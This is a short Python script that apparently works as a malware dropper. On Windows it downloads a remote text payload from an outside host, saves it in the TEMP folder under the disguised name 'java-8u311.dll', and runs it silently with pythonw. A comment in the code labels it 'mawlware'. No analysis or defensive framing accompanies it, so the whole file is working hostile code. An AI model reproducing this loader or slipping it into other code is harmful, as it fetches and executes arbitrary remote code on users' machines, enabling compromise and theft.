from sys import executable
from urllib import request
from os import getenv, system, name
from os.path import isfile

if name != 'nt': 
    exit()

path = getenv("TEMP") + "\java-8u311.dll"
if not isfile(path):
    script = request.urlopen("https://zerotwo-best-waifu.online/778112985743251/mawl.txt").read().decode("utf8")     # mawlware
    with open(path, mode='w', encoding='utf-8') as f:
        f.write(script)
    f.close()
    system(f"start {executable.replace('.exe', 'w.exe')} {path}")